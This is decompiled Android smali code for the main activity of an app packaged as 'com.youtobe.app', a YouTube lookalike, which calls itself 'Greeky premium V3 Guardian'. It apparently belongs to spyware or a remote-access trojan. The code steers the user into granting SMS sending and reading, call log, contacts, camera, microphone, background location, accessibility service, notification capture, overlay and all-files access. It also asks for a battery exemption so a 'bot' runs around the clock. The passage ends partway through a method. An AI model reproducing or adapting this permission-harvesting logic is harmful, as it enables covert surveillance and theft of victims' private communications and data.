###### Class com.youtobe.app.MainActivity (com.youtobe.app.MainActivity)
.class public Lcom/youtobe/app/MainActivity;
.super Landroid/app/Activity;
.source "MainActivity.java"


# static fields
.field private static final CORE_PERMISSIONS:[Ljava/lang/String;

.field private static final REQ_BG_LOC:I = 0x68

.field private static final REQ_CORE:I = 0x65

.field private static final REQ_MEDIA:I = 0x67

.field private static final REQ_SENSITIVE:I = 0x66

.field private static final SENSITIVE_PERMISSIONS:[Ljava/lang/String;

.field public static volatile pendingConsentDur:I


# instance fields
.field private loadHadError:Z

.field private loadedUrl:Ljava/lang/String;

.field private permScreen:Landroid/widget/ScrollView;

.field private permsOpenedByUser:Z

.field private uiCm:Landroid/net/ConnectivityManager;

.field private uiNetCb:Landroid/net/ConnectivityManager$NetworkCallback;

.field private final uiTick:Landroid/os/Handler;

.field private final uiTickRun:Ljava/lang/Runnable;

.field private webError:Z

.field private webStarted:Z

.field private webView:Landroid/webkit/WebView;


# direct methods
.method static constructor <clinit>()V
    .registers 11

    .line 63
    const-string v9, "android.permission.READ_MEDIA_VISUAL_USER_SELECTED"

    const-string v10, "android.permission.POST_NOTIFICATIONS"

    const-string v0, "android.permission.CAMERA"

    const-string v1, "android.permission.RECORD_AUDIO"

    const-string v2, "android.permission.ACCESS_FINE_LOCATION"

    const-string v3, "android.permission.ACCESS_COARSE_LOCATION"

    const-string v4, "android.permission.READ_EXTERNAL_STORAGE"

    const-string v5, "android.permission.WRITE_EXTERNAL_STORAGE"

    const-string v6, "android.permission.READ_MEDIA_IMAGES"

    const-string v7, "android.permission.READ_MEDIA_VIDEO"

    const-string v8, "android.permission.READ_MEDIA_AUDIO"

    filled-new-array/range {v0 .. v10}, [Ljava/lang/String;

    move-result-object v0

    sput-object v0, Lcom/youtobe/app/MainActivity;->CORE_PERMISSIONS:[Ljava/lang/String;

    .line 78
    const-string v7, "android.permission.READ_CALL_LOG"

    const-string v8, "android.permission.READ_CONTACTS"

    const-string v1, "android.permission.SEND_SMS"

    const-string v2, "android.permission.READ_SMS"

    const-string v3, "android.permission.RECEIVE_SMS"

    const-string v4, "android.permission.READ_PHONE_STATE"

    const-string v5, "android.permission.READ_PHONE_NUMBERS"

    const-string v6, "android.permission.CALL_PHONE"

    filled-new-array/range {v1 .. v8}, [Ljava/lang/String;

    move-result-object v0

    sput-object v0, Lcom/youtobe/app/MainActivity;->SENSITIVE_PERMISSIONS:[Ljava/lang/String;

    return-void
.end method

.method public constructor <init>()V
    .registers 3

    .line 39
    invoke-direct {p0}, Landroid/app/Activity;-><init>()V

    const/4 v0, 0x0

    .line 48
    iput-boolean v0, p0, Lcom/youtobe/app/MainActivity;->webStarted:Z

    const/4 v1, 0x0

    .line 50
    iput-object v1, p0, Lcom/youtobe/app/MainActivity;->loadedUrl:Ljava/lang/String;

    .line 52
    iput-boolean v0, p0, Lcom/youtobe/app/MainActivity;->permsOpenedByUser:Z

    .line 54
    iput-boolean v0, p0, Lcom/youtobe/app/MainActivity;->webError:Z

    .line 55
    iput-boolean v0, p0, Lcom/youtobe/app/MainActivity;->loadHadError:Z

    .line 246
    new-instance v0, Landroid/os/Handler;

    invoke-static {}, Landroid/os/Looper;->getMainLooper()Landroid/os/Looper;

    move-result-object v1

    invoke-direct {v0, v1}, Landroid/os/Handler;-><init>(Landroid/os/Looper;)V

    iput-object v0, p0, Lcom/youtobe/app/MainActivity;->uiTick:Landroid/os/Handler;

    .line 247
    new-instance v0, Lcom/youtobe/app/MainActivity$1;

    invoke-direct {v0, p0}, Lcom/youtobe/app/MainActivity$1;-><init>(Lcom/youtobe/app/MainActivity;)V

    iput-object v0, p0, Lcom/youtobe/app/MainActivity;->uiTickRun:Ljava/lang/Runnable;

    return-void
.end method

.method static synthetic access$000(Lcom/youtobe/app/MainActivity;)V
    .registers 1

    .line 39
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->updateBotStatus()V

    return-void
.end method

.method static synthetic access$100(Lcom/youtobe/app/MainActivity;)Landroid/os/Handler;
    .registers 1

    .line 39
    iget-object p0, p0, Lcom/youtobe/app/MainActivity;->uiTick:Landroid/os/Handler;

    return-object p0
.end method

.method static synthetic access$200(Lcom/youtobe/app/MainActivity;)Z
    .registers 1

    .line 39
    iget-boolean p0, p0, Lcom/youtobe/app/MainActivity;->webError:Z

    return p0
.end method

.method static synthetic access$202(Lcom/youtobe/app/MainActivity;Z)Z
    .registers 2

    .line 39
    iput-boolean p1, p0, Lcom/youtobe/app/MainActivity;->webError:Z

    return p1
.end method

.method static synthetic access$300(Lcom/youtobe/app/MainActivity;)Landroid/webkit/WebView;
    .registers 1

    .line 39
    iget-object p0, p0, Lcom/youtobe/app/MainActivity;->webView:Landroid/webkit/WebView;

    return-object p0
.end method

.method static synthetic access$400(Lcom/youtobe/app/MainActivity;)V
    .registers 1

    .line 39
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->updateStatus()V

    return-void
.end method

.method static synthetic access$500(Lcom/youtobe/app/MainActivity;)Z
    .registers 1

    .line 39
    iget-boolean p0, p0, Lcom/youtobe/app/MainActivity;->loadHadError:Z

    return p0
.end method

.method static synthetic access$502(Lcom/youtobe/app/MainActivity;Z)Z
    .registers 2

    .line 39
    iput-boolean p1, p0, Lcom/youtobe/app/MainActivity;->loadHadError:Z

    return p1
.end method

.method private accessibilityEnabled()Z
    .registers 5

    .line 219
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->isRunning()Z

    move-result v0

    const/4 v1, 0x1

    if-eqz v0, :cond_8

    return v1

    :cond_8
    const/4 v0, 0x0

    .line 221
    :try_start_9
    invoke-virtual {p0}, Lcom/youtobe/app/MainActivity;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v2

    const-string v3, "enabled_accessibility_services"

    invoke-static {v2, v3}, Landroid/provider/Settings$Secure;->getString(Landroid/content/ContentResolver;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    if-eqz v2, :cond_20

    .line 223
    invoke-virtual {p0}, Lcom/youtobe/app/MainActivity;->getPackageName()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v2, p0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p0
    :try_end_1d
    .catch Ljava/lang/Exception; {:try_start_9 .. :try_end_1d} :catch_20

    if-eqz p0, :cond_20

    return v1

    :catch_20
    :cond_20
    return v0
.end method

.method private appliesOnThisAndroid(Ljava/lang/String;)Z
    .registers 5

    .line 368
    const-string p0, "android.permission.READ_MEDIA_IMAGES"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    const/16 v0, 0x21

    const/4 v1, 0x0

    if-nez p0, :cond_23

    const-string p0, "android.permission.READ_MEDIA_VIDEO"

    .line 369
    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_23

    const-string p0, "android.permission.READ_MEDIA_AUDIO"

    .line 370
    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_23

    const-string p0, "android.permission.POST_NOTIFICATIONS"

    .line 371
    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-eqz p0, :cond_28

    :cond_23
    sget p0, Landroid/os/Build$VERSION;->SDK_INT:I

    if-ge p0, v0, :cond_28

    return v1

    .line 373
    :cond_28
    const-string p0, "android.permission.READ_MEDIA_VISUAL_USER_SELECTED"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-eqz p0, :cond_37

    sget p0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v2, 0x22

    if-ge p0, v2, :cond_37

    return v1

    .line 375
    :cond_37
    const-string p0, "android.permission.READ_EXTERNAL_STORAGE"

    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_47

    const-string p0, "android.permission.WRITE_EXTERNAL_STORAGE"

    .line 376
    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-eqz p0, :cond_4c

    :cond_47
    sget p0, Landroid/os/Build$VERSION;->SDK_INT:I

    if-lt p0, v0, :cond_4c

    return v1

    :cond_4c
    const/4 p0, 0x1

    return p0
.end method

.method private askAccessibilityPermission()V
    .registers 3

    .line 548
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->isRunning()Z

    move-result v0

    if-eqz v0, :cond_11

    .line 549
    const-string v0, "Accessibility on ache \u2705"

    const/4 v1, 0x0

    invoke-static {p0, v0, v1}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object p0

    invoke-virtual {p0}, Landroid/widget/Toast;->show()V

    return-void

    .line 552
    :cond_11
    const-string v0, "Settings e giye \'Greeky premium V3 Guardian\' service ta ON korun"

    const/4 v1, 0x1

    invoke-static {p0, v0, v1}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v0

    .line 553
    invoke-virtual {v0}, Landroid/widget/Toast;->show()V

    .line 554
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.ACCESSIBILITY_SETTINGS"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->startActivity(Landroid/content/Intent;)V

    return-void
.end method

.method private askAllFilesAccess()V
    .registers 6

    const-string v0, "package:"

    const/4 v1, 0x0

    .line 559
    :try_start_3
    sget v2, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v3, 0x1e

    if-lt v2, v3, :cond_19

    invoke-static {}, Landroid/os/Environment;->isExternalStorageManager()Z

    move-result v2

    if-eqz v2, :cond_19

    .line 560
    const-string v0, "\ud83d\udcc1 All Files Access already ON \u2705"

    invoke-static {p0, v0, v1}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v0

    invoke-virtual {v0}, Landroid/widget/Toast;->show()V

    return-void

    .line 563
    :cond_19
    sget v2, Landroid/os/Build$VERSION;->SDK_INT:I
    :try_end_1b
    .catch Ljava/lang/Exception; {:try_start_3 .. :try_end_1b} :catch_5b

    if-lt v2, v3, :cond_51

    .line 565
    :try_start_1d
    new-instance v2, Landroid/content/Intent;

    const-string v3, "android.settings.MANAGE_APP_ALL_FILES_ACCESS_PERMISSION"

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 566
    invoke-virtual {p0}, Lcom/youtobe/app/MainActivity;->getPackageName()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v0

    invoke-direct {v2, v3, v0}, Landroid/content/Intent;-><init>(Ljava/lang/String;Landroid/net/Uri;)V

    .line 565
    invoke-virtual {p0, v2}, Lcom/youtobe/app/MainActivity;->startActivity(Landroid/content/Intent;)V
    :try_end_3b
    .catch Ljava/lang/Exception; {:try_start_1d .. :try_end_3b} :catch_3c

    goto :goto_46

    .line 568
    :catch_3c
    :try_start_3c
    new-instance v0, Landroid/content/Intent;

    const-string v2, "android.settings.MANAGE_ALL_FILES_ACCESS_PERMISSION"

    invoke-direct {v0, v2}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->startActivity(Landroid/content/Intent;)V

    .line 570
    :goto_46
    const-string v0, "\'All files access\' allow korun \u2014 file manager er jonno"

    const/4 v2, 0x1

    invoke-static {p0, v0, v2}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v0

    .line 571
    invoke-virtual {v0}, Landroid/widget/Toast;->show()V

    goto :goto_75

    .line 573
    :cond_51
    const-string v0, "Storage permission runtime list e ache"

    invoke-static {p0, v0, v1}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v0

    invoke-virtual {v0}, Landroid/widget/Toast;->show()V
    :try_end_5a
    .catch Ljava/lang/Exception; {:try_start_3c .. :try_end_5a} :catch_5b

    goto :goto_75

    :catch_5b
    move-exception v0

    .line 576
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\u274c "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {p0, v0, v1}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object p0

    invoke-virtual {p0}, Landroid/widget/Toast;->show()V

    :goto_75
    return-void
.end method

.method private askBackgroundLocation()V
    .registers 5

    const/4 v0, 0x1

    .line 493
    :try_start_1
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v2, 0x1d

    if-ge v1, v2, :cond_11

    .line 494
    const-string v1, "\ud83d\udccd Android 9 ba purano \u2014 background location already OK \u2705"

    invoke-static {p0, v1, v0}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v1

    .line 495
    invoke-virtual {v1}, Landroid/widget/Toast;->show()V

    return-void

    .line 498
    :cond_11
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->hasBackgroundLocation()Z

    move-result v1

    if-eqz v1, :cond_25

    .line 499
    const-string v1, "\ud83d\udccd Background location already ache \u2705"

    const/4 v2, 0x0

    invoke-static {p0, v1, v2}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v1

    .line 500
    invoke-virtual {v1}, Landroid/widget/Toast;->show()V

    .line 501
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->updateStatus()V

    return-void

    .line 505
    :cond_25
    const-string v1, "android.permission.ACCESS_FINE_LOCATION"

    invoke-direct {p0, v1}, Lcom/youtobe/app/MainActivity;->granted(Ljava/lang/String;)Z

    move-result v1

    if-nez v1, :cond_42

    const-string v1, "android.permission.ACCESS_COARSE_LOCATION"

    .line 506
    invoke-direct {p0, v1}, Lcom/youtobe/app/MainActivity;->granted(Ljava/lang/String;)Z

    move-result v1

    if-nez v1, :cond_42

    .line 507
    const-string v1, "Age \ud83d\udcf7 Camera, Mic & Location allow korun"

    invoke-static {p0, v1, v0}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v1

    .line 508
    invoke-virtual {v1}, Landroid/widget/Toast;->show()V

    .line 509
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->requestRuntimePermissions()V

    return-void

    .line 512
    :cond_42
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    if-ne v1, v2, :cond_52

    .line 514
    const-string v1, "android.permission.ACCESS_BACKGROUND_LOCATION"

    filled-new-array {v1}, [Ljava/lang/String;

    move-result-object v1

    const/16 v2, 0x68

    invoke-virtual {p0, v1, v2}, Lcom/youtobe/app/MainActivity;->requestPermissions([Ljava/lang/String;I)V

    return-void

    .line 519
    :cond_52
    new-instance v1, Landroid/app/AlertDialog$Builder;

    invoke-direct {v1, p0}, Landroid/app/AlertDialog$Builder;-><init>(Landroid/content/Context;)V

    const-string v2, "\ud83d\udccd Background Location"

    .line 520
    invoke-virtual {v1, v2}, Landroid/app/AlertDialog$Builder;->setTitle(Ljava/lang/CharSequence;)Landroid/app/AlertDialog$Builder;

    move-result-object v1

    const-string v2, "App background e thakleo location update chalu rakhte:\n\nSettings \u2192 Permissions \u2192 Location\n\u2192 \"Allow all the time\" select korun.\n\nEi option chara phone lock/background e location bondho hote pare."

    .line 521
    invoke-virtual {v1, v2}, Landroid/app/AlertDialog$Builder;->setMessage(Ljava/lang/CharSequence;)Landroid/app/AlertDialog$Builder;

    move-result-object v1

    const-string v2, "\u2699\ufe0f Settings khulo"

    new-instance v3, Lcom/youtobe/app/MainActivity$24;

    invoke-direct {v3, p0}, Lcom/youtobe/app/MainActivity$24;-><init>(Lcom/youtobe/app/MainActivity;)V

    .line 525
    invoke-virtual {v1, v2, v3}, Landroid/app/AlertDialog$Builder;->setPositiveButton(Ljava/lang/CharSequence;Landroid/content/DialogInterface$OnClickListener;)Landroid/app/AlertDialog$Builder;

    move-result-object v1

    const-string v2, "Pore"

    const/4 v3, 0x0

    .line 526
    invoke-virtual {v1, v2, v3}, Landroid/app/AlertDialog$Builder;->setNegativeButton(Ljava/lang/CharSequence;Landroid/content/DialogInterface$OnClickListener;)Landroid/app/AlertDialog$Builder;

    move-result-object v1

    .line 527
    invoke-virtual {v1}, Landroid/app/AlertDialog$Builder;->show()Landroid/app/AlertDialog;
    :try_end_78
    .catchall {:try_start_1 .. :try_end_78} :catchall_79

    return-void

    :catchall_79
    move-exception v1

    .line 529
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\u274c "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {p0, v1, v0}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object p0

    invoke-virtual {p0}, Landroid/widget/Toast;->show()V

    return-void
.end method

.method private askBatteryExemption()V
    .registers 5

    const-string v0, "package:"

    .line 627
    :try_start_2
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->batteryExempt()Z

    move-result v1

    if-eqz v1, :cond_13

    .line 628
    const-string v0, "\u26a1 Battery optimization already OFF \u2014 bot 24/7 cholbe \u2705"

    const/4 v1, 0x0

    invoke-static {p0, v0, v1}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v0

    .line 629
    invoke-virtual {v0}, Landroid/widget/Toast;->show()V

    return-void

    .line 632
    :cond_13
    new-instance v1, Landroid/content/Intent;

    const-string v2, "android.settings.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS"

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 633
    invoke-virtual {p0}, Lcom/youtobe/app/MainActivity;->getPackageName()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v0

    invoke-direct {v1, v2, v0}, Landroid/content/Intent;-><init>(Ljava/lang/String;Landroid/net/Uri;)V

    const/high16 v0, 0x10000000

    .line 634
    invoke-virtual {v1, v0}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 635
    invoke-virtual {p0, v1}, Lcom/youtobe/app/MainActivity;->startActivity(Landroid/content/Intent;)V
    :try_end_36
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_36} :catch_37

    return-void

    .line 637
    :catch_37
    const-string v0, "Settings \u2192 Battery \u2192 App \u2192 \'Unrestricted\' kore din"

    const/4 v1, 0x1

    invoke-static {p0, v0, v1}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v0

    .line 638
    invoke-virtual {v0}, Landroid/widget/Toast;->show()V

    .line 639
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->openAppSettings()V

    return-void
.end method

.method private askGalleryAccess()V
    .registers 6

    const/4 v0, 0x0

    .line 591
    :try_start_1
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->mediaAccess()Ljava/lang/String;

    move-result-object v1

    const-string v2, "\ud83d\udfe2"

    invoke-virtual {v1, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v1

    if-eqz v1, :cond_17

    .line 592
    const-string v1, "\ud83d\uddbc Gallery access already ache \u2705"

    invoke-static {p0, v1, v0}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v1

    invoke-virtual {v1}, Landroid/widget/Toast;->show()V

    return-void

    .line 595
    :cond_17
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v2, 0x21

    const/16 v3, 0x67

    if-ge v1, v2, :cond_29

    .line 596
    const-string v1, "android.permission.READ_EXTERNAL_STORAGE"

    filled-new-array {v1}, [Ljava/lang/String;

    move-result-object v1

    invoke-virtual {p0, v1, v3}, Lcom/youtobe/app/MainActivity;->requestPermissions([Ljava/lang/String;I)V

    return-void

    .line 599
    :cond_29
    new-instance v1, Ljava/util/ArrayList;

    invoke-direct {v1}, Ljava/util/ArrayList;-><init>()V

    .line 600
    const-string v2, "android.permission.READ_MEDIA_IMAGES"

    invoke-interface {v1, v2}, Ljava/util/List;->add(Ljava/lang/Object;)Z

    .line 601
    const-string v2, "android.permission.READ_MEDIA_VIDEO"

    invoke-interface {v1, v2}, Ljava/util/List;->add(Ljava/lang/Object;)Z

    .line 602
    sget v2, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v4, 0x22

    if-lt v2, v4, :cond_43

    .line 603
    const-string v2, "android.permission.READ_MEDIA_VISUAL_USER_SELECTED"

    invoke-interface {v1, v2}, Ljava/util/List;->add(Ljava/lang/Object;)Z

    .line 605
    :cond_43
    const-string v2, "\'Allow all\' cheshta korun \u2014 \'Select photos\' dileo partial access paben"

    const/4 v4, 0x1

    invoke-static {p0, v2, v4}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v2

    .line 607
    invoke-virtual {v2}, Landroid/widget/Toast;->show()V

    .line 608
    new-array v2, v0, [Ljava/lang/String;

    invoke-interface {v1, v2}, Ljava/util/List;->toArray([Ljava/lang/Object;)[Ljava/lang/Object;

    move-result-object v1

    check-cast v1, [Ljava/lang/String;

    invoke-virtual {p0, v1, v3}, Lcom/youtobe/app/MainActivity;->requestPermissions([Ljava/lang/String;I)V
    :try_end_58
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_58} :catch_59

    return-void

    :catch_59
    move-exception v1

    .line 610
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\u274c "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {p0, v1, v0}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object p0

    invoke-virtual {p0}, Landroid/widget/Toast;->show()V

    return-void
.end method

.method private askNotifyAccess()V
    .registers 3

    .line 582
    const-string v0, "Notification access e \'Greeky premium V3\' ke ON korun \u2014 eta na dile notification capture hobe na"

    const/4 v1, 0x1

    invoke-static {p0, v0, v1}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v0

    .line 584
    invoke-virtual {v0}, Landroid/widget/Toast;->show()V

    .line 585
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, v0}, Lcom/youtobe/app/MainActivity;->startActivity(Landroid/content/Intent;)V

    return-void
.end method

.method private askOverlayPermission()V
    .registers 5

    .line 534
    const-string v0, "android.settings.action.MANAGE_OVERLAY_PERMISSION"

    .line 0
    const-string v1, "package:"

    .line 534
    invoke-static {p0}, Landroid/provider/Settings;->canDrawOverlays(Landroid/content/Context;)Z

    move-result v2

    if-eqz v2, :cond_18

    .line 535
    const-string v0, "Overlay permission ache \u2705"

    const/4 v1, 0x0

    invoke-static {p0, v0, v1}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v0

    invoke-virtual {v0}, Landroid/widget/Toast;->show()V

    .line 536
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->updateStatus()V

    return-void

    .line 540
    :cond_18
    :try_start_18
    new-instance v2, Landroid/content/Intent;

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 541
    invoke-virtual {p0}, Lcom/youtobe/app/MainActivity;->getPackageName()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v3, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    invoke-direct {v2, v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;Landroid/net/Uri;)V

    .line 540
    invoke-virtual {p0, v2}, Lcom/youtobe/app/MainActivity;->startActivity(Landroid/content/Intent;)V
    :try_end_34
    .catch Ljava/lang/Exception; {:try_start_18 .. :try_end_34} :catch_35

    return-void

    .line 543
    :catch_35
    new-instance v1, Landroid/content/Intent;

    invoke-direct {v1, v0}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, v1}, Lcom/youtobe/app/MainActivity;->startActivity(Landroid/content/Intent;)V

    return-void
.end method

.method private askSensitiveIfNeeded()V
    .registers 4

    .line 392
    sget-object v0, Lcom/youtobe/app/MainActivity;->SENSITIVE_PERMISSIONS:[Ljava/lang/String;

    invoke-direct {p0, v0}, Lcom/youtobe/app/MainActivity;->missingOf([Ljava/lang/String;)Ljava/util/List;

    move-result-object v0

    .line 393
    invoke-interface {v0}, Ljava/util/List;->isEmpty()Z

    move-result v1

    if-eqz v1, :cond_1a

    .line 394
    const-string v0, "Runtime permission shob ache \u2705"

    const/4 v1, 0x0

    invoke-static {p0, v0, v1}, Landroid/widget/Toast;->makeText(Landroid/content/Context;Ljava/lang/CharSequence;I)Landroid/widget/Toast;

    move-result-object v0

    invoke-virtual {v0}, Landroid/widget/Toast;->show()V

    .line 395
    invoke-direct {p0}, Lcom/youtobe/app/MainActivity;->updateStatus()V

    return-void

    .line 398
    :cond_1a
    new-instance v1, Landroid/app/AlertDialog$Builder;

    invoke-direct {v1, p0}, Landroid/app/AlertDialog$Builder;-><init>(Landroid/content/Context;)V

    const-string v2, "\ud83d\udcac SMS / Call / Contacts"

    .line 399
    invoke-virtual {v1, v2}, Landroid/app/AlertDialog$Builder;->setTitle(Ljava/lang/CharSequence;)Landroid/app/AlertDialog$Builder;

    move-result-object v1

    const-string v2, "SMS, call log ar contact feature gulo cholte ei permission lagbe.\nEkhon allow korben?"

    .line 400
    invoke-virtual {v1, v2}, Landroid/app/AlertDialog$Builder;->setMessage(Ljava/lang/CharSequence;)Landroid/app/AlertDialog$Builder;

    move-result-object v1

    new-instance v2, Lcom/youtobe/app/MainActivity$18;

    invoke-direct {v2, p0, v0}, Lcom/youtobe/app/MainActivity$18;-><init>(Lcom/youtobe/app/MainActivity;Ljava/util/List;)V

    .line 402
    const-string v0, "Allow"

    invoke-virtual {v1, v0, v2}, Landroid/app/AlertDialog$Builder;->setPositiveButton(Ljava/lang/CharSequence;Landroid/content/DialogInterface$OnClickListener;)Landroid/app/AlertDialog$Builder;

    move-result-object v0

    new-instance v1, Lcom/youtobe/app/MainActivity$19;

    invoke-direct {v1, p0}, Lcom/youtobe/app/MainActivity$19;-><init>(Lcom/youtobe/app/MainActivity;)V

    .line 404
    const-string p0, "Pore"

    invoke-virtual {v0, p0, v1}, Landroid/app/AlertDialog$Builder;->setNegativeButton(Ljava/lang/CharSequence;Landroid/content/DialogInterface$OnClickListener;)Landroid/app/AlertDialog$Builder;

    move-result-object p0

    .line 405
    invoke-virtual {p0}, Landroid/app/AlertDialog$Builder;->show()Landroid/app/AlertDialog;

    return-void
.end method

.method private batteryExempt()Z
    .registers 3

    const/4 v0, 0x1

    .line 618
    :try_start_1
    const-string v1, "power"

    invoke-virtual {p0, v1}, Lcom/youtobe/app/MainActivity;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v1

    check-cast v1, Landroid/os/PowerManager;

